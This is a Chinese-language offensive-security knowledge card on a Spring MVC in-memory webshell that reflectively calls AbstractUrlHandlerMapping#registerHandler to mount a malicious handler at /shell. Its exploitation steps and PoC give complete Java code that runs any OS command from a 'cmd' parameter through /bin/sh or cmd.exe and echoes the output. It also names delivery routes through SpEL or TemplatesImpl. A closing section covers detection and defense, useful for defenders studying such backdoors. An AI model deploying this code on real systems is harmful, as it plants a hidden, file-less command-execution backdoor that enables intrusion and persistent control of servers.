---
id: web-java-framework-spring-abstracturlhandlermapping-registerhandler-memshell
title: Spring 内存马备用注册面：反射 AbstractUrlHandlerMapping#registerHandler 把 Controller 实例挂到 URL 路径
type: scenario
domain: web
path: web/java/framework/spring
technique: spring-abstracturlhandlermapping-registerhandler-memshell
aliases:
- AbstractUrlHandlerMapping registerHandler
- SimpleUrlHandlerMapping 内存马
- Spring registerHandler 动态路由
- Spring UrlHandlerMapping 内存马
- resourceHandlerMapping 注册 handler
tags:
- spring
- spring-mvc
- memshell
- registerhandler
- urlhandlermapping
- dynamic-route
- persistence
- java
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V799
  verified_at: '2026-11-15T04:36:55+08:00'
  notes: 已对照原文与18张调试/源码截图核对：AbstractUrlHandlerMapping 为 URL 映射基类、registerHandler(String,Object) 为 protected、String+lazyInitHandlers=false 时按单例名解析、/ 与 /* 走 root/default handler、冲突抛 IllegalStateException、RequestMappingHandlerMapping 无此方法均与图13-17一致；ContextLoader.getCurrentWebApplicationContext 根上下文与 DispatcherServlet.CONTEXT 子上下文可见性（图8-11）与正文一致。未验证点：原文未给端到端 PoC，卡内 PoC 为按源码补写，未本机执行；原文无受影响版本区间，未设 affected_versions。
---

## 一句话结论

在已能执行 Java 代码的 Spring MVC 应用中，取得运行期已注册进 `DispatcherServlet.handlerMappings` 的 `AbstractUrlHandlerMapping` 子类 Bean（Spring Boot 默认有 `resourceHandlerMapping`/`SimpleUrlHandlerMapping`、`beanNameHandlerMapping`/`BeanNameUrlHandlerMapping`），反射调用其 protected 的 `registerHandler(String urlPath, Object handler)`，把实现了 `org.springframework.web.servlet.mvc.Controller`（或 `HttpRequestHandler`）的恶意对象直接放进 `handlerMap`，即可在不碰 `RequestMappingHandlerMapping` 的情况下新增一条带命令回显的内存路由。

## 原理

- `AbstractUrlHandlerMapping` 是所有按 URL 直接映射 handler 的 `HandlerMapping` 的抽象基类，内部维护 `handlerMap: Map<String, Object>`（配置了 `PathPatternParser` 时还有 `pathPatternHandlerMap`）。`registerHandler` 本是子类在启动初始化时注册静态 handler 用的运行期 API，方法为 protected，运行期调用需反射 `setAccessible(true)`。
- 解析逻辑：若传入的 `handler` 是 String 且 `lazyInitHandlers` 为 false，会通过 `obtainApplicationContext().isSingleton(name)` 判断，是单例 Bean 名就 `getBean` 取出真实对象；传入普通对象（非 String）则原样使用。因此既可以复用已有 Bean 名，也可以直接挂任意可控实例。
- 冲突检查：`handlerMap.get(urlPath)` 已有值且与本次 resolvedHandler 不同时抛 `IllegalStateException`；否则写入 `handlerMap`。特殊路径 `/` 和 `/*` 分别走 `setRootHandler`/`setDefaultHandler`，业务路径走普通 put。
- 为什么 handler 必须实现 `Controller` 或 `HttpRequestHandler`：`DispatcherServlet.doDispatch` 先经 `getHandler` 拿到 `HandlerExecutionChain`，再按 handler 对象找 `HandlerAdapter`。默认适配器为 `HttpRequestHandlerAdapter`、`SimpleControllerHandlerAdapter`（MVC 场景还有 `RequestMappingHandlerAdapter`）；普通 POJO 没有适配器，会抛 no adapter for handler 的 500。实现 `Controller#handleRequest` 或 `HttpRequestHandler#handleRequest` 即可直接拿到 request/response 写回显。
- 为什么选这个 sink：`RequestMappingHandlerMapping#registerMapping` 需要构造或反射拿 `RequestMappingInfo`，受 Spring 4.0+ 与 5.3 起 PathPattern/Patterns 双条件差异影响；`registerHandler` 只接收原始 handler 对象，完全不经过 `RequestMappingInfo`，因此天然绕开这些版本适配问题，代价是必须有一个现成、已被 DispatcherServlet 采信的 `AbstractUrlHandlerMapping` Bean。
- 上下文获取：子上下文用 `RequestContextHolder.currentRequestAttributes().getAttribute("org.springframework.web.servlet.DispatcherServlet.CONTEXT", 0)`；根上下文用 `ContextLoader.getCurrentWebApplicationContext()`（按线程上下文类加载器查 `currentContextPerThread`，取不到时回退 `currentContext`）。子上下文能取到根上下文的 Bean，根上下文取不到子上下文的 Bean；而真正被请求处理的 `DispatcherServlet` 用的是子上下文的 `handlerMappings`，所以注册目标 Bean 必须位于子上下文这一侧。
- 注册结果只存在内存 map 中，进程重启即失效，但传统文件查杀不可见；运行期对 `handlerMap` 做基线比对可以发现新增项。

## 触发条件

- 目标为 Spring MVC（Servlet）应用，且攻击者已在请求线程内取得任意 Java 代码执行能力（SpEL、反序列化、表达式/模板注入等），能在内存中定义并实例化恶意类。
- 上下文中存在已注册到 `DispatcherServlet.handlerMappings` 的 `AbstractUrlHandlerMapping` 子类 Bean：Spring Boot 2.x 默认有 `resourceHandlerMapping`（`SimpleUrlHandlerMapping`）和 `beanNameHandlerMapping`（`BeanNameUrlHandlerMapping`）；传统 Spring MVC 通常在 web.xml/配置中声明 `SimpleUrlHandlerMapping`/`BeanNameUrlHandlerMapping`。
- 恶意 handler 实现 `Controller` 或 `HttpRequestHandler`，且对应 `HandlerAdapter` 已注册（`DispatcherServlet` 默认注册）。
- 注册路径不被网关/全局安全过滤器完全拦截，且与已有 handlerMap 路径不冲突。
- 目标 JDK 允许对 Spring 类（应用类加载器、非 JDK 模块）反射 `setAccessible`；JDK17 只涉及 Spring 自身的 protected 方法，一般无需额外模块打开。

## 利用步骤

1. 取当前请求的 `WebApplicationContext`；请求线程内优先用 `DispatcherServlet.CONTEXT` 属性，取不到时尝试 `ContextLoader.getCurrentWebApplicationContext()` 拿根上下文。
2. 用 `context.getBeansOfType(AbstractUrlHandlerMapping.class)` 枚举映射 Bean，优先选 `SimpleUrlHandlerMapping`/`BeanNameUrlHandlerMapping` 类型的实例（Spring Boot 即 `resourceHandlerMapping`）；必要时检查 `DispatcherServlet` 的 `handlerMappings` 确认该 Bean 在链上。
3. 反射取 `AbstractUrlHandlerMapping.class.getDeclaredMethod("registerHandler", String.class, Object.class)` 并 `setAccessible(true)`。
4. 编写恶意 handler：实现 `Controller#handleRequest(HttpServletRequest, HttpServletResponse)`，读取 `cmd` 参数，按 `os.name` 选 `cmd.exe /c` 或 `/bin/sh -c` 执行，`Scanner` 读全量输出写入 response。
5. 调用 `registerHandler(mapping, "/shell", new EvilHandler())` 完成注册。
6. 访问 `GET /shell?cmd=whoami` 验证；404/500 时依次检查映射 Bean 是否在 DispatcherServlet 链上、handler 是否有适配器、路径是否被前置映射或过滤器拦截。

## PoC

原文只给出 `registerHandler` 的源码与调试截图，未提供完整端到端 PoC；以下为按 Spring 源码补写的最小实现，未在本机执行：

```java
import org.springframework.web.context.WebApplicationContext;
import org.springframework.web.context.request.RequestContextHolder;
import org.springframework.web.servlet.ModelAndView;
import org.springframework.web.servlet.handler.AbstractUrlHandlerMapping;
import org.springframework.web.servlet.mvc.Controller;

import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import java.io.InputStream;
import java.lang.reflect.Method;
import java.util.Scanner;

public class RegisterHandlerShell {
    public static void inject() throws Exception {
        WebApplicationContext ctx = (WebApplicationContext) RequestContextHolder.currentRequestAttributes()
                .getAttribute("org.springframework.web.servlet.DispatcherServlet.CONTEXT", 0);
        // 根上下文备选：WebApplicationContext ctx = ContextLoader.getCurrentWebApplicationContext();

        AbstractUrlHandlerMapping mapping = null;
        for (AbstractUrlHandlerMapping m : ctx.getBeansOfType(AbstractUrlHandlerMapping.class).values()) {
            String n = m.getClass().getName();
            if (n.contains("SimpleUrlHandlerMapping") || n.contains("BeanNameUrlHandlerMapping")) {
                mapping = m;
                break;
            }
        }
        if (mapping == null) return;

        Method register = AbstractUrlHandlerMapping.class
                .getDeclaredMethod("registerHandler", String.class, Object.class);
        register.setAccessible(true);
        register.invoke(mapping, "/shell", new EvilHandler());
    }

    public static class EvilHandler implements Controller {
        @Override
        public ModelAndView handleRequest(HttpServletRequest req, HttpServletResponse resp) throws Exception {
            String cmd = req.getParameter("cmd");
            if (cmd == null) { resp.sendError(404); return null; }
            boolean win = System.getProperty("os.name").toLowerCase().contains("win");
            ProcessBuilder pb = win ? new ProcessBuilder("cmd.exe", "/c", cmd)
                                    : new ProcessBuilder("/bin/sh", "-c", cmd);
            InputStream in = pb.start().getInputStream();
            Scanner s = new Scanner(in).useDelimiter("\\A");
            resp.getWriter().write(s.hasNext() ? s.next() : "");
            resp.getWriter().flush();
            return null;
        }
    }
}
```

投递方式不限：可把上述 `inject()` 放入 SpEL `defineClass` 后的静态块、`TemplatesImpl` translet 构造器等入口执行。

## 变体与关联

- 变体：handler 改为实现 `org.springframework.web.servlet.HttpRequestHandler`，由 `HttpRequestHandlerAdapter` 处理，同样直接操作 response。
- 变体：`registerHandler` 第二个参数传已有单例 Bean 的名字（String），复用容器内某个 Bean 作为 handler；适合无法在内存中定义新类的场景。
- 变体：注册到 `BeanNameUrlHandlerMapping`（`beanNameHandlerMapping`）与注册到 `SimpleUrlHandlerMapping`（`resourceHandlerMapping`）效果相同，取决于哪个 Bean 在 DispatcherServlet 的 handlerMappings 链上且路径未被更早的映射命中。
- 关联：[[web-java-framework-spring-mvc-dynamic-controller-memshell]]（同一场景的 `RequestMappingHandlerMapping#registerMapping` 主流路线，需要构造 `RequestMappingInfo`）、[[web-java-framework-spring-mvc-pathpattern-memshell]]（Spring 5.3+ 下 `RequestMappingInfo` 新旧路径条件差异，本卡完全绕开）、[[web-java-framework-spring-mvc-memshell-translet-ctor-getmappingformethod]]（反序列化 TemplatesImpl 投递 registerMapping）、[[web-java-framework-spring-mvc-interceptor-memshell]]（Interceptor 型内存马）、[[web-java-framework-spring-requestcontextholder-cmd-header-echo]]（RequestContextHolder 取 request/response 的一次性回显载荷）。
- 边界：新 `new SimpleUrlHandlerMapping()` 实例不会被 DispatcherServlet 采信，必须用容器内已挂到 `handlerMappings` 的 Bean；路径冲突会抛 `IllegalStateException`；handler 无适配器时请求 500；`RequestMappingHandlerMapping` 没有 `registerHandler` 方法，不能混用。

## 检测与防御

- 检测：对运行期 `AbstractUrlHandlerMapping.handlerMap`/`pathPatternHandlerMap` 做启动后基线，发现新增 URL 到 handler 的映射即告警（尤其 handler 类是运行期新定义、路径随机或伪装静态资源）。
- 检测：监控对 `AbstractUrlHandlerMapping#registerHandler` 的反射调用栈，以及请求访问新增路径且带 `cmd`/`command` 参数并返回命令输出的组合。
- 防御：消除 SpEL/反序列化/表达式注入等代码执行入口；用 RASP 对 `registerHandler`/`registerMapping` 及 `setAccessible` 做拦截与告警；生产环境锁定路由表，禁止运行期新增映射。
- 响应：重启进程清除内存马；结合 heap dump/Arthas 枚举 `AbstractUrlHandlerMapping` 子类 Bean 的 `handlerMap`，定位异常 handler 与其类加载器。
